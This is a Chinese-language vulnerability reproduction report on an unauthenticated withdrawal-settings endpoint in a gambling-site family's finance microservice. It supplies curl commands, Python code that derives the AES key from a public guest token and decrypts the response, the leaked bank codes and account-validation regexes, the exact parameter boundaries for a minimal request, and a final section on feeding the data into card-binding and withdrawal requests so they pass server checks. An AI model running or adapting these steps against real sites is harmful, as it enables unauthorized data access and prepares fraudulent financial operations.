## 背景

同族白标博彩站群的 `finance-center` 微服务下，提现收款账户的配置读接口 `GET /hall/api/finance/certify/withdrawSettingV3` 没有任何身份校验：只要给出 **两个非秘密业务标识**（`siteCode` + `currency`），就把整份提现收款账户字典交出来。同族还在线的 `withdrawSettingV2` 是第二个并行暴露面。

本条只解决"提现收款账户 DTO 怎么填才能过服务端校验"，**不涉及**任何资金写操作、不读取会员 PII/卡号/余额/订单。

---

## 一、前置条件

| 项 | 要求 |
|---|---|
| 账号 | **不需要**。零凭据，无 Cookie / 无 Authorization / 无会话 |
| 入口 | 必须是 `api_domain`（真实 vhost 域名）或同后端 API 节点；主站前端域名的 `/hall/api/*` 只会回 SPA 404/310B（假阴性） |
| 网络 | **必须直连**：`curl --noproxy '*'` 或 `requests.Session().trust_env=False` / `urllib ProxyHandler({})`。走平台代理常见 TLS EOF 或 200 变 403/502 |
| 依赖 | python3 + pycryptodome（要本地解密响应） |
| 必需的"凭据" | 只有 `siteCode`（须与 vhost 匹配）与 `currency` 两个**非秘密业务标识** |

---

## 二、完整复现

### 0) 匿名取 guest token（仅用于派生解密密钥，不作身份提交）

```bash
curl -sk --noproxy '*' -A "$UA" \
  "https://<api_domain>/hall/api/gohal/getSysInfo?siteCode=1386&os_type=4" \
  -H 'siteCode: 1386' -H 'currency: CNY' -H 'x-data-mode: plain'
# → 200 / ~8018B  {"code":1,"msg":"返回成功",...,"data":{"token":"<GUEST_TOKEN>"}}
```

该 token 是站点静态、公开下发的，**它本身不是身份凭据**；删除 token 头后接口照样返回同样内容（见判据 ③）。

### 1) 一发命中

```bash
curl -sk --noproxy '*' --path-as-is -A "$UA" \
  "https://<api_domain>/hall/api/finance/certify/withdrawSettingV3?siteCode=1386&currency=CNY&language=zh" \
  -H 'siteCode: 1386' -H 'currency: CNY' \
  -D hdr.txt -o body.bin
# 期望：HTTP 200 / 229932B / content-type: text/plain; charset=utf-8
#      响应头 X-Env-Go-Biz-Finance-Center: 0   ← 真进 finance-center 微服务的唯一可靠证据
```

### 2) 本地解密

```python
import base64, hashlib, json
from Crypto.Cipher import AES

IV  = b"5421698523412578"                     # 全站群固定
tok = "<GUEST_TOKEN>"                         # 步骤 0 匿名取得
k1  = hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

raw = open("body.bin", "rb").read()
s   = b"".join(raw.split())
pt  = AES.new(k1, AES.MODE_CBC, IV).decrypt(base64.b64decode(s + b"=" * (-len(s) % 4)))

pad = pt[-1]                                  # 尾部常带 0x0c 类 PKCS7 残块
pt  = pt[:-pad] if 1 <= pad <= 16 and pt[-pad:] == bytes([pad]) * pad else pt.rstrip(b"\x00")
data = json.loads(pt.decode())["data"]
print(list(data.keys()))
# ['bankInfo', 'bankInfoV2', 'betTaskDisplayToggle', 'showWithdrawAccountSwitch', 'withdrawAccountValidationRule']
```

### 3) V2 并行面（未下线，数据不同，不能互相替代）

```bash
curl -sk --noproxy '*' --path-as-is -A "$UA" \
  "https://<api_domain>/hall/api/finance/certify/withdrawSettingV2?siteCode=1386&currency=CNY&language=zh" \
  -H 'siteCode: 1386' -H 'currency: CNY'
# → 200 / 149632B / X-Env-Go-Biz-Finance-Center: 0
# 解密：data keys = ['showWithdrawAccountSwitch', 'withdrawAccountValidationRule', 'bankInfo']
#       bankInfo 351（与 V3 逐条 identical=True）、rule 326（≠ V3 的 344）、switch=2
```

---

## 三、判据（三件套，缺一不可）

1. **形态**：`200` + `229932B`（V3）/ `149632B`（V2）+ 响应头 `X-Env-Go-Biz-Finance-Center: 0`。
   **只看 HTTP 200 会被骗** —— 网关层拦下也是 200。字节数比状态码可靠。
2. **可解密**：用本网关匿名 guest token 派生的 `k1` 能解出 `code:1` 的合法 JSON。错误 key 解出乱码 ⇒ 服务端是按本站 key **现场加密**的业务文档，不是缓存页/通配页。
3. **阴性对照**：以下 action 全部 `404 / 9B "Not Found"` 且 md5 一致（`9d1ead73e678fa2f51a70a933b0bf017`）：
   - `/hall/api/finance/certify/qaRnd<rand>`
   - `/hall/api/finance/certify/withdrawSetting`（无版本号）
   - `getSetting` / `withdrawConfig` / `getWithdrawConfig`

   200+229932B 与 404+9B 是**状态码 + 字节数双重分离**，可排除"统一拦截层伪造 200"。

---

## 四、实测数据（siteCode 1386 / CNY，2026-11-10 两轮一致）

明文 172,436B（compact JSON 157,487 字符），`data` 五个键：

### bankInfo：351 家提现银行白名单

```json
{"en":"ASXHMCBK","Name":"安顺西航南马村镇银行","Img":"https://<站点自有桶>/siteadmin/bank/bank-*.png"}
{"en":"JSB","Name":"晋商银行","Img":"..."}
{"en":"CCB","Name":"中国建设银行","Img":"..."}
```

- `en` 唯一数 = 351，无重名 → 这是一份**完整枚举**，不是抽样
- `bankInfoV2["CNY"]` 同 351 条，与 `bankInfo` 同一批对象
- **用途**：`en` 即同族 `POST /hall/api/finance/certify/bindcard` 请求体 `bank` 字段的**唯一合法值域**。填白名单外的值（如某实例填 `ICBC`）回 `200/80B 41050「不能添加工商银行」` —— 不是参数错，是值域门

### withdrawAccountValidationRule：344 条收款账户校验规则

字段：`{accountType, accountSubType, accountMinLength, accountMaxLength, accountRegexp, accountErrText, keyType}`

```json
{"accountType":1,"accountSubType":1,"accountMinLength":1,"accountMaxLength":50,
 "accountRegexp":"^\\d{1,50}$","accountErrText":"仅支持纯数字","keyType":1,"accountInfo":""}
{"accountType":1,"accountSubType":9,"accountMinLength":1,"accountMaxLength":100,
 "accountRegexp":"^\\w{1,100}$","accountErrText":"账号格式错误","keyType":0,"accountInfo":""}
```

分布统计（可用于快速判断某站是否换过配置）：

| 维度 | 值 |
|---|---|
| rule 总数 | 344（unique `(accountType,accountSubType,accountRegexp)` = **339**） |
| `accountType` 分布 | 7→104 条、1→39、4→21、11→12、5→9、68→5、其余 1~3 条；最小 1 / 最大 **2097**；共 143 个不同 accountType |
| `keyType` 分布 | `0`→237、`1`→104（该收款方式需另填密码/秘钥）、`2`→3 |
| 长度范围 | `accountMinLength` 1 ~ `accountMaxLength` 999 |

### showWithdrawAccountSwitch

值为 `2`（提现收款账户模式的站级开关）。

---

## 五、参数门精确边界（决定"最小请求"到底多小）

| 变体 | 结果 | 结论 |
|---|---|---|
| 只 header 带 `siteCode`，query 不带 | 200 / 229932B | ✅ 任一位置给 siteCode 均可 |
| 只 query 带 `siteCode`，header 不带 | 200 / 229932B | ✅ 同上 |
| header + query **都不带** siteCode | 200 / **117B** `err_code:41000「获取服务器失败」` | ❌ 必须给 |
| siteCode 换成他站（如 1565） | 200 / **102B** `err_code:41009110「限制访问」` | ❌ siteCode 与 vhost 绑定，不可跨站 |
| `currency` 在 header 与 query 同时移除 | 200 / **128B** `err_code:410099「当前设备已被登出」` | ❌ currency 是该 handler 唯一格式门 |
| `token` 头填随机假值 | 200 / **145B** `err_code:410099`（英文文案） | ❌ 必须**整字段删除**，不能填空值/假值 |
| `token` 头整字段删除 | 200 / 229932B，解密 data 与带 token **逐字段 identical=True** | ✅ 这就是"零凭据" |
| `POST` / `PUT` / `DELETE` / `PATCH` 同路径 | 均 `404 / 9B "Not Found"` | ✅ GET 专属路由，不是通配层 |
| `POST` 带 `Content-Length: 0` + `x-data-mode: chipher` | 404 / 9B | 同上 |
| 尾斜杠 `/withdrawSettingV3/?...` | `301` 重定向回无尾斜杠版本 | 路由做了归一化 |

**可删的头部（实测全删不影响）**：`token` / `device` / `timestamp` / `x-request-id` / `x-version` / `domain` / `sign` / `Cookie` / `Authorization`。

---

## 六、失败时的常见原因（按概率排序）

1. **打错前缀**：用了主站前端域名或 `/api/*`。主站 `/hall/api/*` → SPA 404/310B；`/api/*` → openresty 404/552B。必须打 `api_domain`。
2. **只看 HTTP 200**：网关 `410099` / `41000` / `41009110` 全是 200，必须用 `X-Env-Go-Biz-*` 响应头 + 字节数区分。
3. **token 头填了假值**：反被网关设备校验拦；要证零凭据应**整体删除**该头。
4. **key 派生错**：必须 `md5(token + md5(token).hexdigest())[2:18]`，不是 `md5(token)`、也不是完整 hexdigest。
5. **没去填充**：明文尾部常带 0x0c 类 PKCS7 残块，纯 `rstrip(b"\x00")` 会留下尾字节导致 `json.loads` 报 `Extra data`。先试 PKCS7 再 fallback 到 rstrip。
6. **用 md5(body) 当跨请求指纹**：明文 `time` 字段随请求变化，同一 URL 两次 md5 必然不同。用**长度 + 解密后结构**判命中。
7. **拿 POST 测**：该 action 只挂 GET；POST/PUT/DELETE/PATCH 全 404/9B，别误判"接口不存在"。
8. **siteCode 填了别站**：回 `41009110「限制访问」`，不是接口不存在。

---

## 七、为什么定 medium 而非 high

- **泄露物 = 提现闭环的"构造字典 + 值域真值"**：351 个合法 bank 代码 + 344 条 `accountRegexp` / `lengthMin/Max` / `keyType` / `errText` + 站级开关。
- 与 `getPayFieldOss`（468 个充提**渠道**字段契约：`dbField`/`regExpressions`/`payWayId`，回答"填什么字段"）**不是同一份数据**：本条回答"银行卡/账户号填什么**值**才过服务端校验"，且是 `bindcard` 链上 `bank` 字段的唯一真值域来源。端点、数据体、用途均不同。
- 与 `getUserWithdrawAccountRules`（146 个字段的 `dbField` + `regExpressions`）也不同：那是**字段名契约**，本条是**银行枚举 + 账号值域**。
- 不含任何会员 PII、卡号、余额、订单、费率、汇率，未取得会话 → 本身不构成资金流出，但是"提现单/绑卡 DTO 一次通过校验"的**必需前置**。

---

## 八、下游接法（本条的实际价值）

1. 取 `bankInfo[].en` → 填 `bindcard` 的 `bank` 字段（唯一合法值域）。
2. 取 `withdrawAccountValidationRule` 中匹配 `(accountType, accountSubType)` 的行 → 按 `accountRegexp` 造账号、按 `accountMinLength/MaxLength` 控长度、按 `keyType` 判断是否要额外密码字段 → 一次过服务端校验。
3. 用 `showWithdrawAccountSwitch` 判断该站提现收款账户的整体模式，决定走哪条绑卡写面。
4. 换站复用时只看两件事：响应字节数是否落在 229932 / 149632 附近、`X-Env-Go-Biz-Finance-Center` 是否存在。